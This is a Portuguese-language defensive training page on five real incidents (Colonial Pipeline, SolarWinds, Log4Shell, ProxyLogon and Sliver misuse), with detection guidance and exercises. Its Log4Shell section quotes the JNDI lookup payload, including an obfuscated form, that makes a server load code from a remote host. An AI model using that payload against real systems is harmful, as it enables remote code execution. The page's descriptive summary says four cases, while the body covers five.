---
title: Casos reais documentados
description: "Quatro ataques reais contados passo a passo (o ataque à cadeia de software da SolarWinds, as falhas Log4Shell e ProxyLogon e o uso criminoso da ferramenta Sliver), para entender como invasões acontecem na prática e o que a defesa poderia ter visto, separando o que foi comprovado do que é suposição."
nivel: avancado
prerequisitos:
  - ameacas/vulnerabilidades
  - ameacas/threat-intel-e-hunting
sidebar:
  order: 4
---

**Em poucas palavras:** os capítulos anteriores mostraram como ataques acontecem em teoria e no cenário fictício da Hanabi Pay. Aqui estão cinco ataques **reais**, investigados e documentados publicamente, contados primeiro em linguagem simples e depois em detalhe técnico. Eles foram escolhidos porque cada um ensina uma lição diferente: credenciais sem MFA, cadeia de suprimentos, uma falha em biblioteca usada em todo lugar, servidores expostos explorados em massa e ferramentas legítimas usadas por criminosos.

Casos públicos ensinam padrões que se repetem. Ao estudar cada um, separe sempre **o que foi observado** (fato) do **que foi concluído a partir disso** (inferência). Fontes primárias recomendadas: avisos da CISA, relatórios dos fornecedores que investigaram e o [The DFIR Report](https://thedfirreport.com/).

## Como estudar um caso

Para cada caso, procure responder às mesmas perguntas, que você já conhece de [Como ataques acontecem](/ameacas/como-ataques-acontecem/):

1. **Porta de entrada:** como o atacante entrou?
2. **Etapas:** quais táticas do ATT&CK aparecem, e em que ordem?
3. **Descoberta:** quem percebeu, como e quanto tempo depois?
4. **Evidência:** que registros mostrariam cada etapa? Eles existiam no ambiente da vítima?
5. **Defesa:** que controle teria interrompido a cadeia mais cedo?
6. **Fato e inferência:** o que a fonte afirma ter observado, e o que ela conclui ou supõe?

## Colonial Pipeline (2021)

**Em linguagem simples:** a maior rede de oleodutos de combustível da costa leste dos Estados Unidos parou por seis dias por causa de um ransomware. A porta de entrada, segundo o depoimento do próprio presidente da empresa ao Senado americano, foi uma **senha de VPN** de uma conta antiga, que não exigia MFA.

- **O que aconteceu:** em 7 de maio de 2021, a empresa descobriu o ransomware **DarkSide**, operado no modelo de ransomware como serviço, nos sistemas de TI. Por precaução, desligou também a operação do oleoduto, porque não tinha certeza de que conseguiria cobrar os clientes e controlar o fluxo com segurança. Houve falta de combustível em vários estados.
- **Porta de entrada:** acesso à VPN com a senha de uma conta que não estava mais em uso, mas continuava ativa, sem MFA. A forma como a senha foi obtida não foi esclarecida publicamente.
- **Impacto:** cerca de 100 GB de dados roubados antes da cifragem (dupla extorsão) e um resgate de 75 bitcoins, cerca de US$ 4,4 milhões na época. O Departamento de Justiça americano recuperou depois cerca de 63,7 bitcoins.
- **Lição para o SOC:** contas esquecidas são portas abertas. O [ciclo de vida das contas](/fundamentos/identidade-e-autenticacao/) (desativar quem saiu ou não usa mais) e MFA em todo acesso remoto teriam fechado essa porta. Também mostra que um ataque à **TI** pode parar a **operação** física, mesmo sem tocar nos sistemas industriais.

## SolarWinds / SUNBURST (2020)

**Em linguagem simples:** em vez de atacar milhares de empresas uma a uma, o atacante invadiu **uma** fabricante de software de gerenciamento de redes e escondeu uma porta dos fundos (um _backdoor_) dentro de uma atualização oficial. Os clientes instalaram a atualização confiando no fornecedor, como deveriam, e receberam o atacante junto.

- **O que aconteceu:** atualizações legítimas e assinadas do SolarWinds Orion (versões 2019.4 HF5 a 2020.2.1) foram adulteradas durante o processo de build e distribuíram o backdoor SUNBURST para milhares de clientes. Só uma fração deles recebeu ações posteriores.
- **Pós-comprometimento:** loaders TEARDROP/RAINDROP, Cobalt Strike e, sobretudo, ataque à identidade: roubo do certificado de assinatura de tokens do AD FS para forjar tokens SAML (**Golden SAML**) e abuso de credenciais de aplicações no Azure AD para acessar e-mails no Microsoft 365.
- **Como foi descoberto:** a FireEye investigava a própria invasão e notou o cadastro de um dispositivo de MFA incomum para um funcionário.
- **Atribuição:** em abril de 2021, o governo dos EUA atribuiu a campanha ao SVR, serviço de inteligência externa da **Rússia** (APT29, também chamado Cozy Bear, NOBELIUM ou Midnight Blizzard).
- **Termos:** _backdoor_ é um acesso escondido que contorna a autenticação normal. **Golden SAML** é forjar as "credenciais" que o servidor de identidade emite (os tokens SAML que você viu em [Identidade e autenticação](/fundamentos/identidade-e-autenticacao/)), o que permite entrar como qualquer usuário sem saber a senha de ninguém, contornando inclusive o MFA.
- **Lição para o SOC:** software confiável e assinado pode ser o vetor (cadeia de suprimentos), e a identidade na nuvem é parte da superfície de ataque. Monitore cadastro de MFA, credenciais adicionadas a aplicações e anomalias de token.

## Log4Shell, CVE-2021-44228 (2021)

**Em linguagem simples:** o Log4j é uma biblioteca, um pedaço de código pronto, que milhões de programas em Java usam para escrever logs. Ela tinha um recurso que, ao encontrar certo padrão de texto na mensagem, ia buscar algo num servidor externo. Bastava fazer qualquer sistema vulnerável **registrar em log** um texto escolhido pelo atacante (num campo de login, no cabeçalho User-Agent de uma requisição, no nome de um personagem de jogo) para que ele baixasse e executasse código do atacante. O problema: quase ninguém sabia em quais dos seus sistemas o Log4j estava, porque ele vinha embutido dentro de outros produtos.

- **O que é:** RCE no Apache Log4j 2 (versões 2.0-beta9 a 2.14.1). Registrar em log uma string como `${jndi:ldap://servidor/a}` fazia a aplicação buscar e executar código remoto. CVSS 10, incluída no catálogo KEV.
- **Exploração:** varredura em massa começou poucas horas após a divulgação, com muitas ofuscações (`${${lower:j}ndi:...}`). A correção inicial (2.15.0) era incompleta (CVE-2021-45046); a recomendação passou a ser a 2.17.1 ou superior.
- **Detecção:** strings `${jndi:` e variações nos logs de aplicação, WAF e proxy; e, mais importante, **conexões LDAP/RMI/DNS de saída** partindo de servidores, seguidas de processos filhos inesperados (ex.: `java` gerando shell).
- **Termos:** **JNDI** (_Java Naming and Directory Interface_) é um recurso do Java para buscar objetos em serviços de diretório como LDAP. O padrão `${jndi:...}` fazia o Log4j usar esse recurso com um endereço escolhido pelo atacante. O caso tornou popular o **SBOM** (_Software Bill of Materials_), a "lista de ingredientes" de um software, que permite saber quais bibliotecas cada produto contém.
- **Fato x inferência:** encontrar `${jndi:` num log de acesso é fato: houve tentativa. Concluir que o servidor foi comprometido exige evidência da consequência (callback de saída, execução). A maioria dos alertas da época era varredura sem sucesso.

## ProxyLogon (2021) e ProxyShell

**Em linguagem simples:** muitas empresas mantinham o próprio servidor de e-mail Microsoft Exchange, acessível pela internet para que os funcionários lessem e-mails de fora. Uma combinação de falhas permitia a qualquer pessoa na internet, sem senha, executar comandos nesses servidores. Os atacantes instalavam uma pequena página secreta (uma _webshell_, explicada em [Vulnerabilidades](/ameacas/vulnerabilidades/)) para voltar quando quisessem. Depois que as falhas se tornaram públicas, dezenas de milhares de servidores foram comprometidos em poucos dias.

- **ProxyLogon:** cadeia no Microsoft Exchange _on-premises_ (instalado nos servidores da própria empresa): CVE-2021-26855 (SSRF sem autenticação) combinada com CVE-2021-26857, CVE-2021-26858 e CVE-2021-27065, levando a execução de código e instalação de **webshells** (variantes do China Chopper em diretórios do OWA/ECP e `aspnet_client`).
- **Atores:** a Microsoft atribuiu a exploração inicial ao grupo HAFNIUM. Após a divulgação, em março de 2021, vários grupos passaram a explorar em massa.
- **ProxyShell** (agosto de 2021): nova cadeia no Exchange (CVE-2021-34473, CVE-2021-34523 e CVE-2021-31207), muito usada por operadores de ransomware.
- **Detecção:** arquivos `.aspx` novos em diretórios do Exchange, `w3wp.exe` gerando `cmd.exe`/`powershell.exe`, requisições anômalas a `/ecp/` e `/owa/`.
- **Lição:** aplicar o patch não remove um webshell já instalado. Depois de uma exploração em massa, corrigir e **caçar** são etapas separadas.

## Sliver: ferramenta legítima, uso adversário

**Em linguagem simples:** empresas contratam times de **red team** para simular ataques e testar a defesa. Esses times usam ferramentas de controle remoto chamadas **frameworks de C2** (comando e controle). O Sliver é uma delas, gratuita e de código aberto. O problema é que o que serve para simular um atacante também serve para um atacante de verdade, e criminosos passaram a usá-la.

- **O que é:** framework de C2 open source escrito em Go pela Bishop Fox para red teams, com implantes que se comunicam por mTLS, WireGuard, HTTP(S) e DNS.
- **Uso por adversários:** relatórios da Microsoft (2022) e de agências governamentais documentaram o Sliver como alternativa ao Cobalt Strike, usado tanto por criminosos quanto por grupos ligados a Estados.
- **Detecção:** configurações padrão deixam rastros (certificados, perfis HTTP, fingerprints de TLS); regras YARA públicas para os implantes; padrões de beaconing; processos sem assinatura fazendo conexões persistentes de saída.
- **Lição:** "é uma ferramenta de pentest" não encerra a investigação. Confirme se existe um teste autorizado, com escopo e janela, antes de classificar como benigno.

## Como montar o diagrama de um incidente

Represente a cadeia com base em evidências, marcando onde cada elo foi **observado** e onde foi **inferido**:

```text
Acesso inicial → Execução → Persistência → Credenciais → Movimentação lateral → Coleta → Exfiltração/Impacto
   [observado]    [observado]   [inferido]     [observado]        [observado]         [lacuna]    [observado]
```

As lacunas são tão importantes quanto os elos confirmados: elas dizem onde falta telemetria.

## Os casos no mapa do ATT&CK

| Caso | Acesso inicial | Técnicas marcantes depois da entrada | Como foi descoberto |
|---|---|---|---|
| Colonial Pipeline | Contas válidas em serviço remoto (T1078, T1133) | Exfiltração, cifragem de dados (T1486) | Nota de resgate num computador da sala de controle |
| SolarWinds | Cadeia de suprimentos (T1195.002) | Golden SAML (T1606.002), acesso a e-mail na nuvem (T1114.002) | A FireEye notou um cadastro de MFA incomum |
| Log4Shell | Exploração de aplicação exposta (T1190) | Execução de código, mineradores, ransomware, conforme o atacante | Divulgação pública da falha; detecção de tentativas em massa |
| ProxyLogon | Exploração de aplicação exposta (T1190) | Webshell (T1505.003), roubo de credenciais (T1003) | Pesquisadores e fornecedores de segurança notaram exploração antes do patch |
| Sliver | Varia | Comando e controle por protocolos web, DNS ou mTLS (T1071, T1573) | Detecção de beaconing, certificados e implantes |

## Exercícios

1. No caso Colonial Pipeline, quais duas falhas de identidade tornaram o acesso possível? Que evidência nos logs da VPN poderia ter mostrado o problema antes do ransomware?
2. Por que a atualização da SolarWinds passou pelas defesas de milhares de empresas?
3. Durante o Log4Shell, o WAF da Hanabi Pay registrou 4.000 pedidos com `${jndi:`. O que você procuraria para descobrir se algum servidor foi de fato comprometido?
4. Uma empresa aplicou o patch do ProxyLogon uma semana depois da divulgação. Por que isso não encerra o problema?
5. O EDR detecta o Sliver numa estação, e o usuário diz que "é coisa do pessoal de segurança". Como você confirma ou descarta essa explicação?

<details>
<summary>Respostas comentadas</summary>

1. Uma conta que não estava mais em uso continuava **ativa**, e o acesso remoto **não exigia MFA**. Nos logs da VPN, um login de uma conta sem uso recente (primeira vez em meses), de uma origem incomum, seria um sinal claro. Uma revisão periódica de contas inativas também teria desativado a conta.
2. Porque ela era **legítima**: vinha do fornecedor oficial, pelo canal oficial, com assinatura digital válida. Todas as verificações de origem passavam. Além disso, o backdoor esperava dias antes de agir e imitava o tráfego normal do produto. A defesa precisaria olhar o **comportamento** (conexões de saída do servidor Orion para domínios desconhecidos, contas e credenciais novas na nuvem).
3. As consequências: conexões de saída LDAP, RMI ou DNS partindo dos servidores que receberam os pedidos, logo depois deles; processos filhos inesperados do Java (`sh`, `bash`, `curl`, `powershell`); arquivos novos; e se os servidores atingidos de fato usavam uma versão vulnerável do Log4j. Os pedidos, sozinhos, mostram apenas tentativas.
4. Porque o patch impede **novas** explorações, mas não remove o que já foi instalado. Na semana anterior, o servidor pode ter recebido webshells, contas novas ou outros acessos. Depois de corrigir, é preciso caçar: arquivos `.aspx` novos nos diretórios do Exchange, `w3wp.exe` criando processos e acessos às webshells nos logs do IIS.
5. Confirmando com o responsável pela segurança se existe um teste autorizado, com **escopo, janela de tempo e máquinas definidos por escrito**, e se o servidor de C2 detectado é o do time contratado. Sem essa confirmação documentada, o caso deve ser tratado como incidente. A palavra do usuário, sozinha, não basta.

</details>

## Fontes

- CISA. [The Attack on Colonial Pipeline: What We've Learned & What We've Done Over the Past Two Years](https://www.cisa.gov/news-events/news/attack-colonial-pipeline-what-weve-learned-what-weve-done-over-past-two-years), 2023; U.S. Department of Justice. [Department of Justice Seizes $2.3 Million in Cryptocurrency Paid to the Ransomware Extortionists Darkside](https://www.justice.gov/archives/opa/pr/department-justice-seizes-23-million-cryptocurrency-paid-ransomware-extortionists-darkside), 2021. O detalhe da VPN sem MFA vem do depoimento de Joseph Blount ao Comitê de Segurança Interna do Senado dos EUA, em 8 de junho de 2021.
- CISA. [AA20-352A: Advanced Persistent Threat Compromise of Government Agencies, Critical Infrastructure, and Private Sector Organizations](https://www.cisa.gov/news-events/cybersecurity-advisories/aa20-352a), 2020; Mandiant. [Highly Evasive Attacker Leverages SolarWinds Supply Chain to Compromise Multiple Global Victims With SUNBURST Backdoor](https://cloud.google.com/blog/topics/threat-intelligence/evasive-attacker-leverages-solarwinds-supply-chain-compromises-with-sunburst-backdoor), 2020.
- CISA. [Apache Log4j Vulnerability Guidance](https://www.cisa.gov/news-events/news/apache-log4j-vulnerability-guidance); Apache. [Log4j Security Vulnerabilities](https://logging.apache.org/log4j/2.x/security.html).
- Microsoft. [HAFNIUM targeting Exchange Servers with 0-day exploits](https://www.microsoft.com/en-us/security/blog/2021/03/02/hafnium-targeting-exchange-servers/), 2021; CISA. [AA21-062A: Mitigate Microsoft Exchange Server Vulnerabilities](https://www.cisa.gov/news-events/cybersecurity-advisories/aa21-062a).
- Microsoft. [Looking for the 'Sliver' lining: Hunting for emerging command-and-control frameworks](https://www.microsoft.com/en-us/security/blog/2022/08/24/looking-for-the-sliver-lining-hunting-for-emerging-command-and-control-frameworks/), 2022; Bishop Fox. [Sliver](https://github.com/BishopFox/sliver).
